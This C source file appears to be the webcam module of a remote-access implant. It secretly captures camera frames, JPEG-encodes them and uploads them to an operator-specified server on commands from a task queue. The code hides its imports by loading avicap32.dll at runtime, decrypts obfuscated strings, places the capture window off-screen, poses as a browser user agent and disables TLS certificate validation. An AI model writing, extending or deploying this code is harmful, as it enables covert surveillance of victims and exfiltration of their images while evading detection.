#include "zerin.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <stdint.h>

#ifdef _WIN32

#include <windows.h>
#include <vfw.h>
#include <winhttp.h>

/* libjpeg-turbo TurboJPEG API (SIMD-accelerated) */
#include "turbojpeg.h"

/* ── Runtime-loaded avicap32.dll (keep out of IAT) ────────────────── */

typedef HWND (WINAPI *PFN_capCreateCaptureWindowA)(LPCSTR,DWORD,int,int,int,int,HWND,int);
typedef BOOL (WINAPI *PFN_capGetDriverDescriptionA)(UINT,LPSTR,int,LPSTR,int);
static HMODULE g_avicap32;
static PFN_capCreateCaptureWindowA pfn_capCreate;
static PFN_capGetDriverDescriptionA pfn_capGetDesc;

static int load_avicap32(void) {
    if (g_avicap32) return 0;
    g_avicap32 = LoadLibraryA("avicap32.dll");
    if (!g_avicap32) return -1;
    pfn_capCreate = (PFN_capCreateCaptureWindowA)GetProcAddress(g_avicap32, "capCreateCaptureWindowA");
    pfn_capGetDesc = (PFN_capGetDriverDescriptionA)GetProcAddress(g_avicap32, "capGetDriverDescriptionA");
    return (pfn_capCreate && pfn_capGetDesc) ? 0 : -1;
}

/* ── JPEG write buffer ─────────────────────────────────────────────── */

typedef struct {
    uint8_t *data;
    size_t   len;
    size_t   cap;
} webcam_jpeg_buf_t;

/* ── URL parsing (local copy — same as vnc.c) ─────────────────────── */

static int webcam_to_wide(const char *src, wchar_t *dst, size_t dst_chars) {
    return MultiByteToWideChar(CP_UTF8, 0, src, -1, dst, (int)dst_chars);
}

static int webcam_parse_url(const char *url, wchar_t *host, size_t host_chars,
                            INTERNET_PORT *port, int *use_tls, wchar_t *path, size_t path_chars) {
    *use_tls = 0;
    *port = 443;
    const char *p = url;
    if (strncmp(p, "https://", 8) == 0) { *use_tls = 1; *port = 443; p += 8; }
    else if (strncmp(p, "http://", 7) == 0) { *use_tls = 0; *port = 80; p += 7; }
    else return -1;

    const char *slash = strchr(p, '/');
    const char *colon = strchr(p, ':');
    char host_buf[512];
    if (colon && (!slash || colon < slash)) {
        size_t hlen = (size_t)(colon - p);
        if (hlen >= sizeof(host_buf)) return -1;
        memcpy(host_buf, p, hlen); host_buf[hlen] = '\0';
        *port = (INTERNET_PORT)atoi(colon + 1);
    } else if (slash) {
        size_t hlen = (size_t)(slash - p);
        if (hlen >= sizeof(host_buf)) return -1;
        memcpy(host_buf, p, hlen); host_buf[hlen] = '\0';
    } else {
        size_t hlen = strlen(p);
        if (hlen >= sizeof(host_buf)) return -1;
        memcpy(host_buf, p, hlen); host_buf[hlen] = '\0';
    }
    webcam_to_wide(host_buf, host, host_chars);
    if (slash) webcam_to_wide(slash, path, path_chars);
    else { path[0] = L'/'; path[1] = L'\0'; }
    return 0;
}

/* ── YUY2/NV12 conversion helpers ─────────────────────────────────── */

static inline uint8_t clamp_u8(int v) {
    return v < 0 ? 0 : (v > 255 ? 255 : (uint8_t)v);
}

/* Convert a YUY2 frame to RGB (top-down). YUY2 packs as [Y0 U0 Y1 V0] per 2 pixels. */
static void yuy2_to_rgb(const uint8_t *src, uint8_t *dst, int w, int h) {
    for (int row = 0; row < h; row++) {
        const uint8_t *s = src + row * w * 2;
        uint8_t *d = dst + row * w * 3;
        for (int x = 0; x < w; x += 2) {
            int y0 = s[0], u = s[1], y1 = s[2], v = s[3];
            int c = u - 128, e = v - 128;
            d[0] = clamp_u8(y0 + ((359 * e) >> 8));
            d[1] = clamp_u8(y0 - ((88 * c + 183 * e) >> 8));
            d[2] = clamp_u8(y0 + ((454 * c) >> 8));
            d[3] = clamp_u8(y1 + ((359 * e) >> 8));
            d[4] = clamp_u8(y1 - ((88 * c + 183 * e) >> 8));
            d[5] = clamp_u8(y1 + ((454 * c) >> 8));
            s += 4;
            d += 6;
        }
    }
}

/* Convert an NV12 frame to RGB. NV12: full-size Y plane, then interleaved UV at half res. */
static void nv12_to_rgb(const uint8_t *src, uint8_t *dst, int w, int h) {
    const uint8_t *y_plane = src;
    const uint8_t *uv_plane = src + w * h;
    for (int row = 0; row < h; row++) {
        for (int col = 0; col < w; col++) {
            int y = y_plane[row * w + col];
            int uv_idx = (row / 2) * w + (col & ~1);
            int u = uv_plane[uv_idx] - 128;
            int v = uv_plane[uv_idx + 1] - 128;
            uint8_t *d = dst + (row * w + col) * 3;
            d[0] = clamp_u8(y + ((359 * v) >> 8));
            d[1] = clamp_u8(y - ((88 * u + 183 * v) >> 8));
            d[2] = clamp_u8(y + ((454 * u) >> 8));
        }
    }
}

/* ── FourCC constants ─────────────────────────────────────────────── */

#ifndef MAKEFOURCC
#define MAKEFOURCC(a,b,c,d) ((DWORD)(a)|((DWORD)(b)<<8)|((DWORD)(c)<<16)|((DWORD)(d)<<24))
#endif
#define FOURCC_YUY2 MAKEFOURCC('Y','U','Y','2')
#define FOURCC_NV12 MAKEFOURCC('N','V','1','2')

/* ── Webcam state ──────────────────────────────────────────────────── */

#define WEBCAM_FMT_RGB24 1
#define WEBCAM_FMT_RGB32 2
#define WEBCAM_FMT_YUY2  3
#define WEBCAM_FMT_NV12  4

/* Capture mode */
#define WEBCAM_MODE_PREVIEW  0   /* preview callback */
#define WEBCAM_MODE_GDI      1   /* GDI BitBlt fallback */

typedef struct {
    char         token[256];
    char         server_url[1024];
    char         user_agent[256];
    HWND         cap_window;
    volatile LONG running;
    HINTERNET    session;
    HINTERNET    connect;
    wchar_t      host[512];
    INTERNET_PORT port;
    int          use_tls;
    int          quality;
    int          target_fps;
    uint64_t     frame_number;
    int          cap_width;
    int          cap_height;
    int          pixel_format; /* WEBCAM_FMT_* */
    int          bpp;          /* bytes per pixel in raw frame */
    int          device_index; /* VFW device index (0-9), -1 = auto */
    int          capture_mode; /* WEBCAM_MODE_* */
    /* Frame capture callback data */
    uint8_t     *dib_data;
    int          dib_len;
    volatile LONG new_frame;   /* set by callback when fresh data arrives */
    CRITICAL_SECTION dib_lock;
} webcam_state_t;

static webcam_state_t *g_webcam = NULL;
static HANDLE g_webcam_thread = NULL;

/* ── avicap32 frame callback ──────────────────────────────────────── */

static LRESULT CALLBACK webcam_frame_callback(HWND hWnd, LPVIDEOHDR lpVHdr) {
    (void)hWnd;
    webcam_state_t *st = g_webcam;
    if (!st || !lpVHdr || lpVHdr->dwBytesUsed == 0) return 0;

    EnterCriticalSection(&st->dib_lock);
    if (st->dib_data) free(st->dib_data);
    st->dib_len = (int)lpVHdr->dwBytesUsed;
    st->dib_data = (uint8_t *)malloc(st->dib_len);
    if (st->dib_data) {
        memcpy(st->dib_data, lpVHdr->lpData, st->dib_len);
        InterlockedExchange(&st->new_frame, 1);
    }
    LeaveCriticalSection(&st->dib_lock);
    return 0;
}

/* ── POST frame to server ──────────────────────────────────────────── */

static int webcam_post_frame(webcam_state_t *st, const uint8_t *jpeg, size_t jpeg_len,
                             int width, int height) {
    /* Build body: [4:token_len][token][8:frame_num][2:w][2:h][4:jpeg_len][jpeg] */
    uint32_t token_len = (uint32_t)strlen(st->token);
    size_t body_len = 4 + token_len + 8 + 2 + 2 + 4 + jpeg_len;
    uint8_t *body = (uint8_t *)malloc(body_len);
    if (!body) return -1;

    size_t off = 0;
    memcpy(body + off, &token_len, 4); off += 4;
    memcpy(body + off, st->token, token_len); off += token_len;
    memcpy(body + off, &st->frame_number, 8); off += 8;
    uint16_t w16 = (uint16_t)width, h16 = (uint16_t)height;
    memcpy(body + off, &w16, 2); off += 2;
    memcpy(body + off, &h16, 2); off += 2;
    uint32_t jlen = (uint32_t)jpeg_len;
    memcpy(body + off, &jlen, 4); off += 4;
    memcpy(body + off, jpeg, jpeg_len); off += jpeg_len;

    wchar_t path[] = L"/api/vnc/frame";
    DWORD flags = st->use_tls ? (WINHTTP_FLAG_SECURE | WINHTTP_FLAG_BYPASS_PROXY_CACHE) : 0;
    HINTERNET hReq = WinHttpOpenRequest(st->connect, L"POST", path, NULL,
                                         WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    int ok = 0;
    if (hReq) {
        if (st->use_tls) {
            DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                              SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                              SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                              SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
            WinHttpSetOption(hReq, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags));
        }
        wchar_t hdrs[] = L"Content-Type: application/octet-stream\r\n";
        if (WinHttpSendRequest(hReq, hdrs, (DWORD)-1, body, (DWORD)body_len, (DWORD)body_len, 0)) {
            if (WinHttpReceiveResponse(hReq, NULL)) {
                ok = 1;
            }
        }
        WinHttpCloseHandle(hReq);
    }

    free(body);
    st->frame_number++;
    return ok ? 0 : -1;
}

/* ── Try to connect to a webcam device and negotiate format ──────── */

static int webcam_try_connect(webcam_state_t *st) {
    int connected = 0;

    if (st->device_index >= 0 && st->device_index < 10) {
        /* Connect to specific device */
        if (SendMessage(st->cap_window, WM_CAP_DRIVER_CONNECT, (WPARAM)st->device_index, 0))
            connected = 1;
    } else {
        /* Auto-detect: try devices 0-9 */
        for (int dev = 0; dev < 10; dev++) {
            if (SendMessage(st->cap_window, WM_CAP_DRIVER_CONNECT, (WPARAM)dev, 0)) {
                connected = 1;
                break;
            }
        }
    }
    if (!connected) return -1;

    /* Set frame callback (used by preview mode) */
    SendMessage(st->cap_window, WM_CAP_SET_CALLBACK_FRAME, 0, (LPARAM)webcam_frame_callback);

    /* Get current video format */
    BITMAPINFO bmi;
    memset(&bmi, 0, sizeof(bmi));
    int fmt_size = (int)SendMessage(st->cap_window, WM_CAP_GET_VIDEOFORMAT, sizeof(bmi), (LPARAM)&bmi);
    if (fmt_size > 0 && bmi.bmiHeader.biWidth > 0) {
        st->cap_width = bmi.bmiHeader.biWidth;
        st->cap_height = abs(bmi.bmiHeader.biHeight);
    } else {
        st->cap_width = 640;
        st->cap_height = 480;
    }

    /* Try to request RGB24 first (ideal case) */
    BITMAPINFO req_bmi;
    memset(&req_bmi, 0, sizeof(req_bmi));
    req_bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    req_bmi.bmiHeader.biWidth = st->cap_width;
    req_bmi.bmiHeader.biHeight = st->cap_height;
    req_bmi.bmiHeader.biPlanes = 1;
    req_bmi.bmiHeader.biBitCount = 24;
    req_bmi.bmiHeader.biCompression = BI_RGB;
    req_bmi.bmiHeader.biSizeImage = (DWORD)st->cap_width * st->cap_height * 3;
    SendMessage(st->cap_window, WM_CAP_SET_VIDEOFORMAT, sizeof(BITMAPINFO), (LPARAM)&req_bmi);

    /* Re-read the actual format the driver accepted */
    memset(&bmi, 0, sizeof(bmi));
    SendMessage(st->cap_window, WM_CAP_GET_VIDEOFORMAT, sizeof(bmi), (LPARAM)&bmi);
    if (bmi.bmiHeader.biWidth > 0) {
        st->cap_width = bmi.bmiHeader.biWidth;
        st->cap_height = abs(bmi.bmiHeader.biHeight);
    }

    /* Detect the pixel format */
    DWORD comp = bmi.bmiHeader.biCompression;
    int bits = bmi.bmiHeader.biBitCount;

    if (comp == BI_RGB && bits == 24) {
        st->pixel_format = WEBCAM_FMT_RGB24;
        st->bpp = 3;
    } else if (comp == BI_RGB && bits == 32) {
        st->pixel_format = WEBCAM_FMT_RGB32;
        st->bpp = 4;
    } else if (comp == FOURCC_YUY2 || (comp == BI_RGB + 1 && bits == 16)) {
        st->pixel_format = WEBCAM_FMT_YUY2;
        st->bpp = 2;
    } else if (comp == FOURCC_NV12) {
        st->pixel_format = WEBCAM_FMT_NV12;
        st->bpp = 1;
    } else {
        st->pixel_format = WEBCAM_FMT_YUY2;
        st->bpp = 2;
    }

    /* Resize capture window to match actual capture resolution.
       VFW preview mode renders frames TO the window — a 1x1 window
       prevents both preview callbacks and GDI BitBlt from working. */
    SetWindowPos(st->cap_window, NULL, 0, 0,
                 st->cap_width, st->cap_height, SWP_NOMOVE | SWP_NOZORDER);

    /* Enable preview mode — driver streams frames and invokes
       the WM_CAP_SET_CALLBACK_FRAME callback automatically. */
    {
        DWORD preview_ms = 1000 / (st->target_fps > 0 ? st->target_fps : 10);
        SendMessage(st->cap_window, WM_CAP_SET_PREVIEWRATE, (WPARAM)preview_ms, 0);
        SendMessage(st->cap_window, WM_CAP_SET_PREVIEW, (WPARAM)TRUE, 0);
    }

    return 0;
}

/* ── GDI fallback: read frame directly from capture window DC ──────── */

static int webcam_gdi_grab(webcam_state_t *st, uint8_t *rgb_buf, int w, int h) {
    /* Grab frame into capture window buffer */
    SendMessage(st->cap_window, WM_CAP_GRAB_FRAME_NOSTOP, 0, 0);

    /* Read pixels from the capture window via GDI BitBlt */
    HDC hdc_cap = GetDC(st->cap_window);
    if (!hdc_cap) return -1;

    HDC hdc_mem = CreateCompatibleDC(hdc_cap);
    if (!hdc_mem) { ReleaseDC(st->cap_window, hdc_cap); return -1; }

    HBITMAP hbmp = CreateCompatibleBitmap(hdc_cap, w, h);
    if (!hbmp) { DeleteDC(hdc_mem); ReleaseDC(st->cap_window, hdc_cap); return -1; }

    HBITMAP old_bmp = (HBITMAP)SelectObject(hdc_mem, hbmp);
    BitBlt(hdc_mem, 0, 0, w, h, hdc_cap, 0, 0, SRCCOPY);

    /* Read the bitmap bits as top-down RGB24 */
    BITMAPINFO bmi;
    memset(&bmi, 0, sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = w;
    bmi.bmiHeader.biHeight = -h; /* negative = top-down */
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 24;
    bmi.bmiHeader.biCompression = BI_RGB;

    int ok = GetDIBits(hdc_mem, hbmp, 0, (UINT)h, rgb_buf, &bmi, DIB_RGB_COLORS);

    SelectObject(hdc_mem, old_bmp);
    DeleteObject(hbmp);
    DeleteDC(hdc_mem);
    ReleaseDC(st->cap_window, hdc_cap);

    if (!ok) return -1;

    /* GetDIBits returns BGR — swap to RGB in-place */
    size_t row_stride = ((size_t)w * 3 + 3) & ~(size_t)3;
    for (int row = 0; row < h; row++) {
        uint8_t *p = rgb_buf + (size_t)row * row_stride;
        for (int x = 0; x < w; x++) {
            uint8_t t = p[0]; p[0] = p[2]; p[2] = t;
            p += 3;
        }
    }

    return 0;
}

/* ── Convert callback DIB data to RGB ──────────────────────────────── */

static int webcam_convert_callback_dib(webcam_state_t *st, uint8_t *rgb_buf) {
    int w = st->cap_width;
    int h = st->cap_height;

    switch (st->pixel_format) {
    case WEBCAM_FMT_RGB24:
    case WEBCAM_FMT_RGB32: {
        size_t src_row_size = (size_t)w * st->bpp;
        size_t src_stride = (src_row_size + 3) & ~(size_t)3;
        size_t expected = src_stride * (size_t)h;
        if ((size_t)st->dib_len < expected) return -1;
        for (int row = 0; row < h; row++) {
            const uint8_t *s = st->dib_data + (size_t)(h - 1 - row) * src_stride;
            uint8_t *d = rgb_buf + (size_t)row * w * 3;
            for (int x = 0; x < w; x++) {
                d[x * 3 + 0] = s[x * st->bpp + 2]; /* R */
                d[x * 3 + 1] = s[x * st->bpp + 1]; /* G */
                d[x * 3 + 2] = s[x * st->bpp + 0]; /* B */
            }
        }
        return 0;
    }
    case WEBCAM_FMT_YUY2: {
        size_t expected = (size_t)w * h * 2;
        if ((size_t)st->dib_len < expected) return -1;
        yuy2_to_rgb(st->dib_data, rgb_buf, w, h);
        return 0;
    }
    case WEBCAM_FMT_NV12: {
        size_t expected = (size_t)w * h * 3 / 2;
        if ((size_t)st->dib_len < expected) return -1;
        nv12_to_rgb(st->dib_data, rgb_buf, w, h);
        return 0;
    }
    }
    return -1;
}

/* ── Capture thread ────────────────────────────────────────────────── */

static DWORD WINAPI webcam_capture_thread(LPVOID param) {
    webcam_state_t *st = (webcam_state_t *)param;

    /* Init WinHTTP */
    wchar_t ua_wide[256];
    webcam_to_wide(st->user_agent, ua_wide, 256);
    st->session = WinHttpOpen(ua_wide, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!st->session) goto cleanup;

    wchar_t path_buf[512];
    webcam_parse_url(st->server_url, st->host, 512, &st->port, &st->use_tls, path_buf, 512);
    st->connect = WinHttpConnect(st->session, st->host, st->port, 0);
    if (!st->connect) goto cleanup;

    /* Load avicap32.dll at runtime (not in IAT) */
    if (load_avicap32() != 0) goto cleanup;

    /* Create capture window — positioned off-screen, sized at default resolution.
       Will be resized to actual capture resolution in webcam_try_connect(). */
    char wcam_cls[32];
    obf_decrypt_to(OBF_WEBCAM_CLASS, wcam_cls, sizeof(wcam_cls));
    st->cap_window = pfn_capCreate(wcam_cls, WS_POPUP,
                                   -32000, -32000, 640, 480, NULL, 0);
    if (!st->cap_window) goto cleanup;

    /* Connect to webcam with format negotiation — starts preview mode */
    if (webcam_try_connect(st) != 0) goto cleanup;

    /* Capture loop */
    webcam_jpeg_buf_t jpeg = { NULL, 0, 0 };
    uint8_t *rgb_buf = NULL;
    size_t rgb_cap = 0;
    MSG msg;
    DWORD start_tick = GetTickCount();
    DWORD sleep_ms = 1000 / (st->target_fps > 0 ? st->target_fps : 10);

    while (InterlockedCompareExchange(&st->running, 1, 1) == 1) {
        /* Pump window messages — preview mode delivers frames via messages */
        while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }

        int w = st->cap_width;
        int h = st->cap_height;
        size_t rgb_size = (size_t)w * h * 3;

        /* Ensure RGB buffer is allocated */
        if (rgb_size > rgb_cap) {
            uint8_t *tmp = (uint8_t *)realloc(rgb_buf, rgb_size);
            if (tmp) { rgb_buf = tmp; rgb_cap = rgb_size; }
            else { Sleep(10); continue; }
        }

        int got_frame = 0;

        if (st->capture_mode == WEBCAM_MODE_PREVIEW) {
            /* Primary: check if preview callback delivered a frame */
            if (InterlockedCompareExchange(&st->new_frame, 0, 0)) {
                InterlockedExchange(&st->new_frame, 0);
                EnterCriticalSection(&st->dib_lock);
                if (st->dib_data && st->dib_len > 0) {
                    got_frame = (webcam_convert_callback_dib(st, rgb_buf) == 0);
                }
                LeaveCriticalSection(&st->dib_lock);
            }

            /* If no frames from preview after 3 seconds, switch to GDI fallback */
            if (!got_frame && st->frame_number == 0 &&
                (GetTickCount() - start_tick) > 3000) {
                SendMessage(st->cap_window, WM_CAP_SET_PREVIEW, (WPARAM)FALSE, 0);
                st->capture_mode = WEBCAM_MODE_GDI;
            }
        }

        if (st->capture_mode == WEBCAM_MODE_GDI) {
            /* Fallback: grab frame + read via GDI BitBlt */
            got_frame = (webcam_gdi_grab(st, rgb_buf, w, h) == 0);
        }

        if (got_frame && rgb_buf) {
            /* Encode JPEG via TurboJPEG */
            {
                static tjhandle tj = NULL;
                if (!tj) tj = tjInitCompress();
                if (tj) {
                    unsigned long maxSize = tjBufSize(w, h, TJSAMP_420);
                    if (jpeg.cap < maxSize) {
                        uint8_t *nb = (uint8_t *)realloc(jpeg.data, maxSize);
                        if (nb) { jpeg.data = nb; jpeg.cap = maxSize; }
                    }
                    if (jpeg.data && jpeg.cap >= maxSize) {
                        unsigned long jpegSize = (unsigned long)jpeg.cap;
                        unsigned char *jpegBuf = jpeg.data;
                        int rc = tjCompress2(tj, rgb_buf,
                            w, 0, h, TJPF_RGB,
                            &jpegBuf, &jpegSize,
                            TJSAMP_420, st->quality,
                            TJFLAG_FASTDCT | TJFLAG_NOREALLOC);
                        jpeg.data = jpegBuf;
                        jpeg.len = (rc == 0) ? (size_t)jpegSize : 0;
                    } else {
                        jpeg.len = 0;
                    }
                } else {
                    jpeg.len = 0;
                }
            }

            if (jpeg.len > 0) {
                webcam_post_frame(st, jpeg.data, jpeg.len, w, h);
            }
        }

        Sleep(got_frame ? sleep_ms : 1);
    }

    /* Cleanup capture */
    if (st->capture_mode == WEBCAM_MODE_PREVIEW)
        SendMessage(st->cap_window, WM_CAP_SET_PREVIEW, (WPARAM)FALSE, 0);
    SendMessage(st->cap_window, WM_CAP_DRIVER_DISCONNECT, 0, 0);
    DestroyWindow(st->cap_window);

    if (jpeg.data) free(jpeg.data);
    if (rgb_buf) free(rgb_buf);

cleanup:
    if (st->connect) WinHttpCloseHandle(st->connect);
    if (st->session) WinHttpCloseHandle(st->session);
    return 0;
}

/* ── Command handlers ──────────────────────────────────────────────── */

int cmd_webcam_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 2) {
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("webcam_start requires token and url args");
        return -1;
    }

    /* Stop any existing session */
    if (g_webcam) {
        InterlockedExchange(&g_webcam->running, 0);
        if (g_webcam_thread) {
            WaitForSingleObject(g_webcam_thread, 5000);
            CloseHandle(g_webcam_thread);
            g_webcam_thread = NULL;
        }
        DeleteCriticalSection(&g_webcam->dib_lock);
        if (g_webcam->dib_data) free(g_webcam->dib_data);
        free(g_webcam);
        g_webcam = NULL;
    }

    webcam_state_t *st = (webcam_state_t *)calloc(1, sizeof(webcam_state_t));
    if (!st) {
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("out of memory");
        return -1;
    }

    strncpy(st->token, task->args[0], sizeof(st->token) - 1);
    strncpy(st->server_url, task->args[1], sizeof(st->server_url) - 1);
    strncpy(st->user_agent, "Mozilla/5.0", sizeof(st->user_agent) - 1);
    st->quality = (task->num_args >= 3 && task->args[2]) ? atoi(task->args[2]) : 60;
    if (st->quality < 10) st->quality = 10;
    if (st->quality > 100) st->quality = 100;
    st->device_index = (task->num_args >= 4 && task->args[3]) ? atoi(task->args[3]) : -1;
    st->target_fps = 10;
    st->running = 1;
    st->frame_number = 0;
    st->capture_mode = WEBCAM_MODE_PREVIEW;
    InitializeCriticalSection(&st->dib_lock);

    g_webcam = st;
    g_webcam_thread = CreateThread(NULL, 0, webcam_capture_thread, st, 0, NULL);

    if (!g_webcam_thread) {
        DeleteCriticalSection(&st->dib_lock);
        free(st);
        g_webcam = NULL;
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("failed to create webcam thread");
        return -1;
    }

    result->success = 1;
    result->output = _strdup("cam started");
    return 0;
}

int cmd_webcam_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    if (!g_webcam) {
        result->success = 1;
        result->output = _strdup("no webcam session active");
        return 0;
    }

    InterlockedExchange(&g_webcam->running, 0);
    if (g_webcam_thread) {
        WaitForSingleObject(g_webcam_thread, 5000);
        CloseHandle(g_webcam_thread);
        g_webcam_thread = NULL;
    }
    DeleteCriticalSection(&g_webcam->dib_lock);
    if (g_webcam->dib_data) free(g_webcam->dib_data);
    free(g_webcam);
    g_webcam = NULL;

    result->success = 1;
    result->output = _strdup("cam stopped");
    return 0;
}

/* ── webcam_list: enumerate available VFW capture devices ──────────── */

int cmd_webcam_list(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    if (load_avicap32() != 0) {
        result->success = 0;
        result->error_code = -1;
        result->error_message = _strdup("failed to load avicap32.dll");
        return -1;
    }

    char output[2048];
    int pos = 0;

    for (int i = 0; i < 10; i++) {
        char name[256] = {0};
        char desc[256] = {0};
        if (pfn_capGetDesc((UINT)i, name, sizeof(name), desc, sizeof(desc))) {
            pos += snprintf(output + pos, sizeof(output) - (size_t)pos,
                            "%d|%s|%s\n", i, name, desc);
            if (pos >= (int)sizeof(output) - 1) break;
        }
    }

    if (pos == 0) {
        result->success = 1;
        result->output = _strdup("no webcam devices found");
        return 0;
    }

    result->success = 1;
    result->output = _strdup(output);
    return 0;
}

#else /* !_WIN32 */

int cmd_webcam_start(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    result->success = 0;
    result->error_code = -1;
    result->error_message = _strdup("webcam not supported on this platform");
    return -1;
}

int cmd_webcam_stop(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    result->success = 0;
    result->error_code = -1;
    result->error_message = _strdup("webcam not supported on this platform");
    return -1;
}

int cmd_webcam_list(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;
    result->success = 0;
    result->error_code = -1;
    result->error_message = _strdup("webcam not supported on this platform");
    return -1;
}

#endif /* _WIN32 */
